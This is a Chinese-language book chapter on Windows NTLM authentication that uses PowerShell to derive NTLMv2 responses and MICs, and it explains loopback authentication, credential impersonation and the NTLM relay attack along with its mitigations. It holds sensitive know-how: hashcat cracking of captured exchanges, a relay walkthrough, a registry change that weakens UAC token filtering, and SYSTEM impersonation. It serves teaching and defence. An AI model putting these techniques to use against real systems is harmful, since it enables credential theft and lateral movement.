根据客户端的请求，输出中还包含 `TargetName`，在本例中为服务器的域名，由 `TargetTypeDomain` 标志指示。如果服务器不在域网络中，`TargetName` 将是服务器的计算机名，并且令牌将改用 `TargetTypeServer` 标志。

CHALLENGE 令牌包含由 LSA 生成的随机 8 字节服务器质询。下一步中计算的所有值都依赖于该质询的值；由于每次请求的质询都不同，这可以防止攻击者捕获先前的身份验证交换并将其重放给服务器。令牌的最后一部分是目标信息，由 `TargetInfo` 标志的存在指示。这包含有关服务器的其他详细信息。

请注意，NTLM 可以在无连接模式下工作，在这种模式下，客户端从不发送初始的 NEGOTIATE 消息。在这种情况下，身份验证过程从服务器的 CHALLENGE 消息开始。然而，无连接 NTLM 身份验证在实践中很少使用。

##### 将令牌传回客户端

接下来，服务器必须将 CHALLENGE 令牌发送到客户端的身份验证上下文。在真实的网络协议中，这将通过网络进行，但在 代码清单 13-4 中，我们在同一脚本中传递该令牌。




```
PS> Update-LsaClientContext -Client $client -Token $server.Token
PS> $authToken = $client.Token
PS> Format-LsaAuthToken -Token $client.Token
<NTLM AUTHENTICATE>
Flags      : Unicode, RequestTarget, NTLM, AlwaysSign, ExtendedSessionSecurity,
TargetInfo, Version, Key128Bit, Key56Bit
Domain     : GRAPHITE
UserName   : user
Workstation: GRAPHITE
LM Response: 000000000000000000000000000000000000000000000000 ❶
<NTLMv2 Challenge Response>
NT Response          : 532BB4804DD9C9DF418F8A18D67F5510 ❷
Challenge Verison    : 1
Max Challenge Verison: 1
Reserved 1           : 0x0000
Reserved 2           : 0x00000000
Timestamp            : 5/1 5:14:01 PM
Client Challenge     : 0EC1FF45C43619A0 ❸
Reserved 3           : 0x00000000
NbDomainName - DOMAIN
NbComputerName - GRAPHITE
DnsDomainName - domain.local
DnsComputerName - GRAPHITE.domain.local
DnsTreeName - domain.local
Timestamp - 5/1 5:14:01 PM
Flags - MessageIntegrity ❹
SingleHost - Z4 0x0 - Custom Data: 0100000000200000 Machine ID: 5FB8... ❺
ChannelBinding - 00000000000000000000000000000000 ❻
TargetName -
</NTLMv2 Challenge Response>
MIC        : F0E95DBEB53C885C0619FB61C5AF5956 ❼
```


*代码清单 13-4：更新客户端以进行 NTLM 身份验证并格式化 AUTHENTICATE 令牌*

我们使用 `Update-LsaClientContext` 命令，该命令再次调用 `InitializeSecurityContext`，并传入原始凭据句柄和 CHALLENGE 令牌。如果 `InitializeSecurityContext` 接受该令牌，LSA 将生成最终的 AUTHENTICATE 令牌，然后我们可以对其进行格式化。这是唯一依赖于密码值的令牌；其他两个令牌可以在没有任何特殊知识的情况下生成。

AUTHENTICATE 令牌以最终协商的标志和用户信息（包括用户名和域）开头。由于我们使用的是本地账户，域设置为工作站名称 `GRAPHITE`。接下来是 LM 响应，在本例中全为零 ❶。LM 响应通常被禁用，这就是为什么它未被指定，而 NTLMv2 根本不使用 LM 哈希。

我们现在继续到完整的 NTLMv2 响应，其中包含大量信息。首先是 8 字节的 NT 响应 ❷，在协议文档中也称为 `NTProofStr`。我们稍后将回到这个值是如何计算的。在 NT 响应之后是协议的各种参数，包括 8 字节的客户端质询 ❸。NTLMv1 已经包含服务器质询以防止重放，但 NTLMv2 添加了客户端质询，使攻击者更难使用 AUTHENTICATE 令牌来破解用户的密码。

破解用户密码

虽然 NTLM 身份验证协议不会直接泄露用户的密码，但身份验证令牌生成的值与密码存在因果关系。如果攻击者能让用户向他们控制的服务进行身份验证，他们就可以使用令牌中的值发起暴力攻击，检索密码的原始值，然后以该用户身份进行身份验证。

暴力破解可能非常耗时，尤其是当密码较长且包含多种字符时。为了加速密码破解，攻击者可能会使用彩虹表，其中包含针对不同密码的认证令牌值的许多预计算派生结果。这个过程在只有密码未知时效果最佳；否则，攻击者必须为每个未知值（如服务器质询）构建一套新的彩虹表。由于攻击者可以在用户连接时固定服务器质询，但客户端质询是随机生成的，因此彩虹表最适用于不涉及客户端质询的NTLMv1。

彩虹表的具体工作原理超出了本书的范围，但如果你有兴趣了解更多，可以在网上找到大量资源。如今，由于NTLMv1的弃用以及商品显卡性能的提升加速了暴力破解计算，彩虹表已不再流行。如果你捕获了NTLMv2交换，可以使用诸如hashcat之类的工具，在单台系统上不到一小时内暴力破解所有少于八个字符的密码。你还可以从云计算平台购买计算资源，对更复杂的密码发起攻击。

AUTHENTICATE令牌从CHALLENGE消息中复制了大部分目标信息，尽管它包含了一些额外的条目。标志表明消息包含一个带有MessageIntegrity值❹的MIC，你很快就会看到。SingleHost标志包含生成AUTHENTICATE令牌的客户端机器的随机ID❺。ChannelBinding和TargetName❻值用于防止凭据中继，我们稍后也会回到这种攻击；在这种情况下，标志未指定。最后是MIC，一种基于密钥的MD5哈希消息认证码（HMAC），计算范围涵盖当前交换中发送和接收的认证令牌❼。哈希的密钥在认证过程中计算，MIC用于检测令牌是否被篡改。

客户端将AUTHENTICATE令牌发送给服务器，服务器再次调用AcceptSecurityContext，并将令牌传递给它。LSA执行必要的计算，以验证NT响应是否与预期值匹配，以及MIC是否有效，表明令牌未被篡改。如果两个值都与预期值匹配，则认证成功。

NTLMv1和NTLMv2生成的格式化输出之间存在几个差异。首先，如果使用NTLMv1，AUTHENTICATE令牌中的NT响应将是一个24字节的二进制值，而不是代码清单 13-4中看到的结构化响应。例如，它可能看起来像下面这样：


```
NT Response: 96018E031BBF1666211D91304A0939D27EA972776C6C0191
```


你还可以通过查看标志和LM哈希来区分NTLMv1和NTLMv2 Session。如果设置了ExtendedSessionSecurity标志，则表明正在使用NTLMv2 Session；否则，系统正在使用NTLMv1。在NTLMv2中，LM哈希字段被重新用于包含客户端质询，这可能会让你感到困惑，因为你可能认为已协商了LM哈希。你可以通过客户端质询仅8字节长来区分哈希和客户端质询，如下所示：


```
LM Response: CB00748C3F04CB5700000000000000000000000000000000
```


剩余的16字节用零填充。

##### 请求令牌对象

现在认证过程已完成，服务器可以通过QuerySecurityContextToken API请求LSA为已认证用户生成Token对象，如代码清单 13-5所示。




```
PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> if ((Test-LsaContext $client) -and (Test-LsaContext $server)) {
    Use-NtObject($token = Get-LsaAccessToken $server) {
        Get-NtLogonSession -Token $token
    }
}
LogonId           UserName       LogonType SessionId
-------           --------       --------- ---------
00000000-0057D74A GRAPHITE\user  Network   0
```


*代码清单 13-5：完成NTLM认证过程*

我们首先再次调用Update-LsaServerContext以完成认证过程。一旦所有令牌都已传输，客户端和服务器上下文将进入*完成状态*，这意味着它们不再需要任何信息来完成认证过程。你可以使用Test-LsaContext命令验证此状态。

认证完成后，我们可以调用Get-LsaAccessToken命令返回用户的Token对象。我们显示Token的登录会话，并验证它使用了网络认证。

网络认证与本地管理员

作为网络认证交换的结果，LSA使用本地或域策略中的组和特权生成一个令牌对象。如果认证用户既是本地用户又是本地管理员组的成员，并且UAC已启用，则会出现一个特殊情况。在这种情况下，LSA会为认证生成UAC过滤令牌，而不是完整的管理员令牌。这限制了本地管理员使用本地账户访问远程服务的能力，因为一旦他们向远程系统认证，就不再是管理员，这可能会阻止他们正确使用该服务。

如果Windows系统已加入域，域用户被添加到本地管理员组时不会受到此策略的限制。例如，Windows默认将域管理员添加到本地管理员组，因此他们不会受到过滤的影响。您还可以通过使用以下命令在注册表中设置系统策略来禁用过滤；然而，与所有系统修改一样，这可能会削弱系统的安全性，您应仅在测试系统上使用：

```
PS> New-ItemProperty -Name "LocalAccountTokenFilterPolicy" -Value 1
-Force -PropertyType DWORD
-Path 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'
```

另一个设置，FilterNetworkAuthenticationTokens，将始终过滤网络认证令牌，无论其来源如何。此设置默认处于禁用状态。

#### 加密派生过程

在正常的 NTLMv2 交换中，客户端不会把明文密码或 NT 哈希直接发送给服务器；它发送的是由账户凭据、服务器质询和客户端随机数共同计算出的响应。不过，这并不意味着捕获响应没有风险：攻击者可以离线猜测密码并重新计算响应进行比对；如果取得 NT 哈希，也可能将其作为可复用的认证材料用于特定的传递哈希攻击。下面使用 PowerShell 分步计算 NTLMv2 响应和 MIC。需要准备账户密码，以及 CHALLENGE 和 AUTHENTICATE 认证令牌。

我们还需要一个函数来计算一组字节的 HMAC-MD5。HMAC 是基于哈希函数构造的消息认证码（MAC），用于验证数据是否被篡改以及是否由持有相应密钥的一方生成；它不是公钥数字签名。我们将在派生过程中多次使用此函数，该函数定义在代码清单 13-6中。

```
PS> function Get-Md5Hmac {
  ❶ Param(
        $Key,
        $Data
    )

    $algo = [System.Security.Cryptography.HMACMD5]::new($Key)
    if ($Data -is [string]) {
        $Data = [System.Text.Encoding]::Unicode.GetBytes($Data)
    }
  ❷ $algo.ComputeHash($Data)
}
```

*代码清单 13-6：定义Get-Md5Hmac函数*

该函数创建 .NET 的 `HMACMD5` 对象，并以指定密钥计算数据的 HMAC❶❷。如果输入是字符串，则先通过 `.NET Encoding.Unicode` 转换为字节数组。这里的 `Unicode` 指 Windows/.NET 使用的 UTF-16 little-endian 编码，而不是 UTF-8；NTLM 规范中的 `UNICODE()` 也采用相应的 UTF-16LE 字节表示。

下一个函数计算 NT 单向函数版本 2（NTOWFv2），如代码清单 13-7 所示。它将密码、用户名和域名转换为 16 字节的响应密钥 `ResponseKeyNT`，后续 NTProofStr 的计算会使用该密钥。

```
PS> function Get-NtOwfv2 {
    Param(
        $Password,
        $UserName,
        $Domain
    )

  ❶ $key = Get-MD4Hash -String $Password
  ❷ Get-Md5Hmac -Key $key -Data ($UserName.ToUpperInvariant() + $Domain)
}

❸ PS> $key = Get-NtOwfv2 -Password "pwd" -UserName $authToken.UserName
-Domain $authToken.Domain
PS> $key | Out-HexDump
❹ D6 B7 52 89 D4 54 09 71 D9 16 D5 23 CD FB 88 1F
```

*代码清单 13-7：定义NT单向函数*

首先，代码对密码的 UTF-16LE 字节计算 MD4，得到 NT OWF（通常称为 NT 哈希）❶。它不是对 UTF-8 密码文本直接计算 MD4。NTLMv2 随后以该 NT OWF 作为 HMAC-MD5 的密钥，对 `Uppercase(User) || UserDom` 的 UTF-16LE 字节计算 HMAC❷，得到 `ResponseKeyNT`。注意，规范只要求将用户名转换为大写，域名按 `UserDom` 提供的值参与拼接；不要把“用户名和域名都转大写”当作算法步骤。本例中用户名为 `user`、域名为 `GRAPHITE`，所以输入文本为 `USERGRAPHITE`。

要执行此操作，我们调用刚刚定义的Get-NtOwfv2函数，使用AUTHENTICATE令牌中的用户名和域❸，这些值存储在$authToken变量中。该函数生成一个16字节的密钥❹。

现在我们有了基于用户密码的密钥，我们将使用它通过代码清单 13-8中定义的函数来计算NT响应值。

```
PS> function Get-NtProofStr {
    Param(
        $Key,
        $ChallengeToken,
        $AuthToken
    )

  ❶ $data = $ChallengeToken.ServerChallenge
    $last_index = $AuthToken.NtChallengeResponse.Length - 1
    $data += $AuthToken.NtChallengeResponse[16..$last_index]
  ❷ Get-Md5Hmac -Key $Key -Data $data
}
PS> $proof = Get-NtProofStr -Key $key -ChallengeToken $ChallengeToken
-AuthToken $AuthToken
PS> $proof | Out-HexDump
❸ 53 2B B4 80 4D D9 C9 DF 41 8F 8A 18 D6 7F 55 10
```

*代码清单 13-8：计算NtProofStr值*

现在使用 `ResponseKeyNT` 计算 NTLMv2 响应。AUTHENTICATE_MESSAGE 中的 `NtChallengeResponse` 由两部分组成：开头 16 字节是 `NTProofStr`，后续字节是 `NTLMv2_CLIENT_CHALLENGE` 结构❶。代码将 CHALLENGE_MESSAGE 的 8 字节 `ServerChallenge` 与这段客户端挑战结构拼接，再以 `ResponseKeyNT` 作为 HMAC-MD5 密钥计算 `NTProofStr`❷。

客户端挑战结构不是任意填充数据。它包含响应版本、保留字段、时间戳、客户端生成的 8 字节随机数，以及服务器在 TargetInfo 中提供并由客户端回送的 AV_PAIR 列表。时间戳和客户端随机数使响应与本次挑战关联；AV_PAIR 则可携带计算机/域名、目标 SPN 和通道绑定等信息。`NTProofStr` 是对这些输入的完整性证明，不是单独的 NT 哈希。

服务器或域控制器会根据账户的 `ResponseKeyNT` 和收到的挑战数据重新计算 `NTProofStr`，并与客户端响应的前 16 字节比较；域账户的验证通常由域控制器完成。验证成功后，域控制器还会返回 `SessionBaseKey`，供目标服务器建立后续安全上下文。参见 [MS-NLMP：NTLM v2 Authentication](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/5e550938-91d4-459f-b67d-75d70009e3f3)。

![NTLMv2 响应与会话密钥派生](./image/diagrams/ntlmv2-key-derivation.svg)

*补充示意图：密码派生出 `ResponseKeyNT`，再生成 `NTProofStr` 和 `SessionBaseKey`；`ExportedSessionKey` 最终用于 MIC 以及后续消息的签名/密封。*

响应验证与消息完整性保护是两个不同步骤。`NTProofStr` 用于证明客户端掌握相应凭据并绑定本次质询；MIC 则在协议要求时保护 NEGOTIATE、CHALLENGE 和 AUTHENTICATE 三条握手消息免遭篡改。MIC 字段并非在每个 AUTHENTICATE_MESSAGE 中都无条件出现：NTLMv2 通过 TargetInfo 中 `MsvAvFlags` 的 `0x00000002` 位表示客户端提供了 MIC。下面通过代码清单 13-9 计算本例中的 MIC。

```
PS> function Get-Mic {
    Param(
        $Key,
        $Proof,
        $NegToken,
        $ChallengeToken,
        $AuthToken
    )

  ❶ $session_base_key = Get-Md5Hmac -Key $Key -Data $Proof

    $auth_data = $AuthToken.ToArray()
  ❷ [array]::Clear($auth_data, $AuthToken.MessageIntegrityCodeOffset, 16)
  ❸ $data = $NegToken.ToArray() + $ChallengeToken.ToArray() + $auth_data
  ❹ Get-Md5Hmac -Key $session_base_key -Data $data
}
PS> $mic = Get-Mic -Key $key -Proof $proof -NegToken $NegToken
-ChallengeToken $ChallengeToken -AuthToken $AuthToken
PS> $mic | Out-HexDump
❺ F0 E9 5D BE B5 3C 88 5C 06 19 FB 61 C5 AF 59 56
```

*代码清单 13-9：计算消息完整性代码*

`Get-Mic` 接受 `ResponseKeyNT`、`NTProofStr` 和三条握手消息。第一步计算 `SessionBaseKey = HMAC-MD5(ResponseKeyNT, NTProofStr)`❶。随后将 AUTHENTICATE_MESSAGE 中的 16 字节 MIC 字段清零❷，再按原始字节顺序拼接 NEGOTIATE_MESSAGE、CHALLENGE_MESSAGE 和 AUTHENTICATE_MESSAGE❸。最后以 `SessionBaseKey` 计算 HMAC-MD5，得到 MIC❹❺。

这里的变量命名很重要：`SessionBaseKey` 不是明文密码，也不是 NT 哈希；它是通过本次 NTLMv2 响应派生的 128 位会话基础密钥。对于 NTLMv2，`KeyExchangeKey` 等于 `SessionBaseKey`。如果没有协商密钥交换，`ExportedSessionKey` 就使用该密钥；如果协商了 `KEY_EXCH` 且同时启用了签名或密封，则会另外生成随机 `ExportedSessionKey`，再用 `KeyExchangeKey` 保护它。下一节的代码清单 13-15 会补上这一分支。

#### 传递认证

NTLM 采用质询—响应模型。客户端需要具备能够生成相应响应的账户凭据信息；验证方则需要掌握该账户的验证信息，或能够请求权威认证机构执行验证。对于独立计算机上的本地账户，目标计算机通常依据本机 SAM 中保存的账户验证材料完成验证。

域成员服务器通常不保存全部域用户的密码验证信息，因此可以利用域控制器的 Netlogon 服务完成传递认证（Pass-through Authentication）。图 13-2 展示了客户端、目标服务器与域控制器参与的域账户 NTLM 认证过程。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure13-2.webp)

图 13-2：NTLM 传递认证概述

NTLM 身份验证过程正常开始：客户端向服务器发送 NEGOTIATE 令牌 ❶，服务器生成质询并通过 CHALLENGE 令牌将其返回给客户端 ❷。然后，客户端使用用户的 NT 哈希生成 AUTHENTICATE 令牌，并将其发送给服务器 ❸。

目标成员服务器不能仅凭本地 SAM 验证远程域账户的 NTLM 响应。它通过 Netlogon 安全通道向域控制器提交网络登录验证信息，包括账户标识、服务器质询和客户端响应。域控制器根据 Active Directory 中的账户验证材料重新计算并检查响应；验证成功后，还会向成员服务器返回 `SessionBaseKey` 等建立安全上下文所需的信息。相关接口由 [MS-NRPC](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nrpc/) 定义。

域控制器负责验证域账户的质询—响应，并返回认证结果及会话基础密钥；目标服务器负责建立本地安全上下文、生成访问令牌，并按应用协议执行后续完整性和机密性保护。域控制器不需要成为客户端与目标服务器之间所有应用数据的中继点，也不负责目标资源的最终授权判断。

正常的 NTLM 网络认证不会将用户的密码或 NT 哈希交给目标成员服务器。服务器获得的是此次认证相关的安全上下文及会话信息，而不是可以任意代表该用户向其他服务器重新认证的通用凭据。因此，在常见的多层服务环境中会出现所谓的双跳问题（Double-hop Problem）。

这种行为限制了前端服务自动将用户身份用于后端认证的能力。多层应用如果确实需要代表用户访问后端资源，应使用适当的身份委派机制，并明确限定可委派范围。Kerberos 提供了相应的委派机制，第 14 章会进一步介绍。

![NTLM：本地与域账户的验证位置](./image/diagrams/ntlm-validation-authority.svg)

*补充示意图：两种账户场景共享基本质询—响应交互；不同之处是目标服务器使用的权威验证机构。示意图不包含具体算法或消息字段。*

#### 本地回环认证

在之前的示例中，我选择在获取出站身份验证凭据句柄时指定用户名和域。虽然集成 Windows 身份验证不要求你指定用户名或域，但如果你想在本地机器上创建网络登录会话，则需要这样做。让我们修改 代码清单 13-1 中的脚本，以在不指定用户名或域的情况下构建出站凭据：


```
PS> $credout = New-LsaCredentialHandle -Package "NTLM" -UseFlag Outbound
```


现在重新运行身份验证会话。格式化后的令牌应类似于 代码清单 13-10 中的内容。




```
<NTLM NEGOTIATE>
Flags: Unicode, Oem, RequestTarget, NTLM, OemDomainSupplied,
OemWorkstationSupplied, AlwaysSign, ExtendedSessionSecurity, Version,
Key128Bit, Key56Bit
❶ Domain: DOMAIN
Workstation: GRAPHITE
Version: 10.0.XXXXX.XX

<NTLM CHALLENGE>
❷ Flags     : Unicode, RequestTarget, NTLM, LocalCall,...
TargetName: DOMAIN
Challenge : 9900CFB9C182FA39
❸ Reserved  : 5100010000000000
Version   : 10.0.XXXXX.XX
--snip--

<NTLM AUTHENTICATE>
❹ Flags      : Unicode, RequestTarget, NTLM, LocalCall,...
❺ LM Response:
NT Response:
Version    : 10.0.XXXXX.XX
MIC        : 34D1F09E07EF828ABC2780335EE3E452

PS> Get-NtLogonSession -Token $token
LogonId           UserName       LogonType         SessionId
-------           --------       ---------         ---------
❻ 00000000-000A0908 GRAPHITE\user  Interactive       2

PS> Get-NtTokenId -Authentication
LUID
----
❼ 00000000-000A0908
```


*代码清单 13-10：来自本地回环认证的格式化令牌*

你可能会注意到，这三个认证令牌都发生了变化。第一个变化出现在NEGOTIATE令牌中，现在它包含了域名和工作站名称❶。接下来的变化发生在CHALLENGE令牌中：出现了一个新标志LocalCall❷，并且之前为零的Reserved字段现在有了值❸。LocalCall标志表示认证来自本地机器，而Reserved字段是创建CHALLENGE令牌的服务器安全上下文的唯一标识符。

最后的变化出现在AUTHENTICATE令牌中。虽然LocalCall标志仍然存在❹，但LM响应和NT响应字段现在完全为空❺。这明确表明认证过程已经改变。如果我们检查最终令牌对象的登录会话，会发现它是一个交互式会话，而不是网络会话❻。原因是LSA已将调用者的令牌副本返回给服务器，正如通过比较登录ID与有效令牌中的认证ID所看到的那样❼。

让我们更仔细地看看LocalCall标志。它的值基于NEGOTIATE认证令牌中的域名和工作站名称。如果这些值指向本地机器，则启用本地回环认证。初始令牌中没有其他唯一标识符来触发该标志，并且不需要有正在进行的出站认证过程来选择该标志。此外，该标志未在NEGOTIATE令牌的标志中指定，因此它不是在客户端和服务器之间协商的。

在撰写本文时，微软未在*MS-NLMP*中记录LocalCall标志，大概是因为它不应在本地机器之外被支持。然而，如你所见，仅提供正确的NEGOTIATE令牌就会触发本地回环认证。记录此标志将有助于诊断可能因该标志在网络中出现而导致的认证失败。

为什么LSA要实现本地回环认证？一个原因是网络认证会导致用户被重新认证，而某些本地服务（如SMB）允许本地交互用户访问文件共享，但不允许网络用户。因此，这种本地回环允许SMB服务器看到本地用户并授予访问权限。

#### 替代客户端凭据

我们已经看到了如何使用PowerShell命令以调用用户身份进行认证。这通常是你想要实现的行为，因为当前用户通常希望以自身身份访问某些网络资源。然而，底层API支持多种机制，允许你以不同用户身份通过网络进行认证。更改用户身份很有用，因为它使你无需交互式重新认证即可访问网络资源。

##### 使用显式凭据

如果你知道新用户的完整凭据，可以在创建客户端认证上下文的凭据句柄时指定它们。为此，调用New-LsaCredentialHandle并传递UserName、Domain和Password参数。

然而，你可能不希望将用户密码留在PowerShell的命令历史中。一种替代方案是指定ReadCredential参数，它将从用户处读取凭据，而不会将其存储在命令历史中。代码清单 13-11显示了一个示例。




```
PS> $cout = New-LsaCredentialHandle -Package NTLM -UseFlag Outbound 
-ReadCredential
PS> UserName: admin
PS> Domain: GRAPHITE
PS> Password: ********
```


*代码清单 13-11：使用用户指定的凭据创建凭据句柄*

现在，你可以将凭据句柄传递给New-LsaClientContext以创建客户端上下文。你不需要更改服务器端，它使用LSA管理的凭据。

##### 模拟令牌

在创建凭据句柄时，LSA通常根据调用用户的身份来确定要使用的网络凭据，该身份从调用SSPI API的进程的主令牌中检索。但是，如果你有另一个用户的令牌，你可以在创建凭据句柄时模拟该用户，以使用不同的身份。以管理员身份运行代码清单 13-12中的命令。




```
PS> $credout = Invoke-NtToken -System {
    New-LsaCredentialHandle -Package "NTLM" -UseFlag Outbound
}
```


*代码清单 13-12：为* SYSTEM *用户创建凭据句柄*

在代码清单 13-12中，我们为*SYSTEM*用户创建了一个凭据句柄。*SYSTEM*用户没有显式密码可用于使用代码清单 13-11中的方法进行认证；因此，你必须模拟令牌来为其创建凭据句柄。

在调用 `New-LsaCredentialHandle` 命令时，您只需模拟令牌一次。后续用于创建和更新客户端上下文的所有调用都不需要您模拟该令牌。

如果您拥有完整的凭据，另一种方法是使用 `NewCredentials` 登录类型创建令牌，这在第12章中简要提及。这将创建一个具有相同本地用户身份的令牌，但会替换网络身份验证凭据，如代码清单 13-13所示。




```
PS> $password = Read-Host -AsSecureString -Prompt "Password"
PS> $new_token = Get-NtToken -Logon -LogonType NewCredentials
-User "Administrator" -Domain "GRAPHITE" -SecurePassword $password
PS> $credout = Invoke-NtToken $new_token {
    New-LsaCredentialHandle -Package "NTLM" -UseFlag Outbound
}
```


*代码清单 13-13：使用 NewCredentials 令牌创建凭据句柄*

在这里，我们通过使用 `Get-NtToken` 命令生成一个 `NewCredentials` 类型的令牌来创建凭据句柄，然后在调用 `New-LsaCredentialHandle` 时模拟该令牌。

您可能会想，既然知道完整的凭据，为什么不直接在创建凭据句柄时指定它们呢？在本例中，这确实是更简单的解决方案。然而，有时您无法直接控制凭据句柄的创建。这种情况可能发生在网络身份验证发生在另一个API内部，而该API使用调用者的身份来访问远程资源时。在这种情况下，您可以在调用该API时模拟 `NewCredentials` 令牌，以使用您指定的凭据。重要的是，由于模拟，只有网络凭据会改变；本地身份保持不变，因此您不会意外地使用错误的用户账户访问本地资源。

让我们通过描述一种针对NTLM身份验证协议的实际攻击来结束本章。这种攻击允许您在不需知道用户密码的情况下，重新利用另一个用户的凭据。

### NTLM 中继攻击

NTLM 有一个值得注意的特点：身份验证由 LSA 执行，但身份验证令牌在网络中的传输依赖客户端和服务器应用程序。LSA 本身无法确认当前令牌最终会被发送到哪台计算机。它需要客户端和服务器应用程序协助完成这一过程。

这种设计带来了一个安全问题：攻击者可以利用*NTLM 中继（NTLM Relay）*，将客户端发往攻击者的身份验证请求转发给另一台服务器。在本节中，我们将分析这一攻击的基本原理，以及 Microsoft 为缓解该问题引入的保护机制。

#### 攻击概述

图 13-3 展示了 NTLM 中继攻击的基本场景。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure13-3.webp)

图 13-3：NTLM 中继攻击示例

这个场景涉及三台计算机：一台 Windows 客户端、一台 Windows 服务器，以及攻击者控制的计算机。攻击者希望访问服务器上的 SMB 文件共享，但自己没有完成 NTLM 身份验证所需的凭据。另一方面，客户端拥有可以访问目标服务器的凭据。由于 Windows 集成身份验证的存在，只要客户端应用程序被请求进行身份验证，它就可能在无需用户交互的情况下自动使用当前凭据。

攻击者首先需要诱使客户端连接到自己控制的 Web 服务器。虽然攻击者最终想访问的是 SMB 共享，但客户端发起的 NTLM 身份验证并不局限于 SMB；HTTP 等其他支持身份验证的协议也可以承载 NTLM 令牌。诱使客户端建立连接，有时只需在客户端会访问的网页中嵌入一张指向攻击者 Web 服务器的图片。

客户端连接到攻击者的 HTTP 服务后，攻击者启动 NTLM 身份验证流程，客户端随即发送 NEGOTIATE 令牌❶。攻击者不需要解析或验证该令牌，而是建立到目标 SMB 服务器的连接，并将收到的 NEGOTIATE 令牌原样转发给服务器❷。

SMB 服务器返回 CHALLENGE 令牌。攻击者将该令牌转发给客户端，以继续身份验证流程❸。客户端随后向攻击者的 Web 服务器发送 AUTHENTICATE 令牌；攻击者再将它转发给 SMB 服务器❹。

如果 SMB 服务器接受客户端提供的凭据，攻击者就成功建立了一个以客户端身份通过身份验证的 SMB 连接，而整个过程中攻击者并不知道用户的密码。

这种攻击会造成严重的安全风险。Microsoft 尝试通过向 NTLM 添加更多功能来缓解问题。不过，由于 NTLM 和 SMB 都是历史悠久的协议，出于向后兼容的考虑，部分新功能需要客户端和服务器主动选择使用，并不能在所有环境中强制启用。下面介绍 Windows 提供的几种缓解机制。

#### 活动服务器质询记录：反射防护

一种特殊的中继方式是 NTLM 反射（reflection）：攻击者把本机服务发出的 NTLM 质询—响应交换转回同一台计算机上的另一个服务，试图让该计算机接受自己刚刚发出的质询。它与把认证转发到另一台主机的常规 NTLM Relay 不同。

Windows 的 NTLM 实现会跟踪本机当前发出的服务器质询，并在客户端处理挑战时检查是否出现本机质询反射的情形。若检测到用于响应的质询值属于本机正在使用的活动服务器质询，系统会拒绝相应认证，以限制这类本地反射攻击。

这项检查的保护范围很窄：它针对的是本机质询被反射回本机的情形，不能替代 SMB 签名、EPA/通道绑定、目标服务绑定或其他针对跨主机转发攻击的措施。服务器质询是 8 字节随机值；随机性有助于降低碰撞概率，但不能把这项检查理解为通用的防中继机制。

#### 签名与密封

要让认证后的应用数据也受到密码学保护，应用程序必须把 NTLM 派生的会话密钥用于后续消息，而不能只完成身份验证就认为连接已经防止中继。SSPI 提供两组通用操作：`MakeSignature` / `VerifySignature` 为消息生成并验证完整性签名；`EncryptMessage` / `DecryptMessage` 则在完整性保护之外提供机密性，这一机制称为*密封（Sealing）*。这些操作使用认证上下文派生出的签名密钥和密封密钥，而不是把 AUTHENTICATE_MESSAGE 中的 MIC 当作后续每条应用消息的签名。

在 NTLMv2 中，`SessionBaseKey` 经 `KXKEY` 处理得到 `KeyExchangeKey`；对于 NTLMv2，二者相同。如果协商标志同时包含 `KEY_EXCH` 与 `SIGN` 或 `SEAL`，客户端会生成一个随机的 16 字节 `ExportedSessionKey`，并将它通过 RC4 使用 `KeyExchangeKey` 加密，放入 AUTHENTICATE_MESSAGE 的 `EncryptedRandomSessionKey` 字段。服务器验证响应后解密该字段，双方再从相同的 `ExportedSessionKey` 派生方向不同的签名密钥和密封密钥。若未使用这一密钥交换分支，`ExportedSessionKey` 就是 `KeyExchangeKey`。因此，不能把随机导出的会话密钥说成直接由密码哈希“加密生成”，也不能把 MIC、会话密钥和应用消息签名混为一谈。参见 [MS-NLMP：Client Receives a CHALLENGE_MESSAGE](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/c0250a97-2940-40c7-82fb-20d208c71e96) 和 [Server Response Checking](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nlmp/34a9417d-7cc0-43b0-b61c-1f19740df66f)。

注意，NTLM 的 MIC 保护的是三条认证握手消息；它不会自动替应用协议签名后续数据。应用必须实际调用 SSPI 的签名/密封操作，或由 SMB 等外层协议使用协商得到的会话密钥实施自己的消息保护。

创建客户端或服务器上下文时，可以通过 `RequestAttribute` 参数向 SSPI 请求完整性或机密性服务，例如 `Integrity` 或 `Confidentiality`。这只是应用对安全上下文能力的请求；服务端应用仍必须检查协商结果，并在协议层要求和实际使用相应保护。仅仅在客户端请求 `Integrity`，不等于远端服务已经强制要求所有后续消息都经过签名。下面的命令在创建客户端上下文时请求完整性保护：

~~~
PS> $client = New-LsaClientContext -CredHandle $credout -RequestAttribute Integrity
~~~

代码清单 13-14 展示了在创建客户端和服务器上下文时请求 `Integrity` 属性后，客户端生成的 AUTHENTICATE 令牌。

~~~
<NTLM AUTHENTICATE>
❶ Flags      : Unicode, RequestTarget, Signing, NTLM, AlwaysSign,
ExtendedSessionSecurity, TargetInfo, Version,
Key128Bit, KeyExchange, Key56Bit
--snip--
</NTLMv2 Challenge Response>
❷ Session Key: 5B13E92C08E140D37E156D2FE4B0EAB9
Version    : 10.0.18362.15
MIC        : 5F5E9B1F1556ADA1C07E83A715A7809F
~~~

*代码清单 13-14：检查 AUTHENTICATE 令牌中的会话密钥*

输出显示，客户端请求完整性保护后，AUTHENTICATE_MESSAGE 中出现了 `Signing` 和 `KeyExchange` 等标志❶。若请求 `Confidentiality`，还会协商 `Sealing`。但需要准确理解字段关系：只有当 `KEY_EXCH` 与 `SIGN` 或 `SEAL` 同时成立时，协议才会使用独立的随机 `ExportedSessionKey`，并在 AUTHENTICATE_MESSAGE 的 `EncryptedRandomSessionKey` 字段中携带其加密值❷；它不是 NTLMv2_CLIENT_CHALLENGE blob 的一部分。

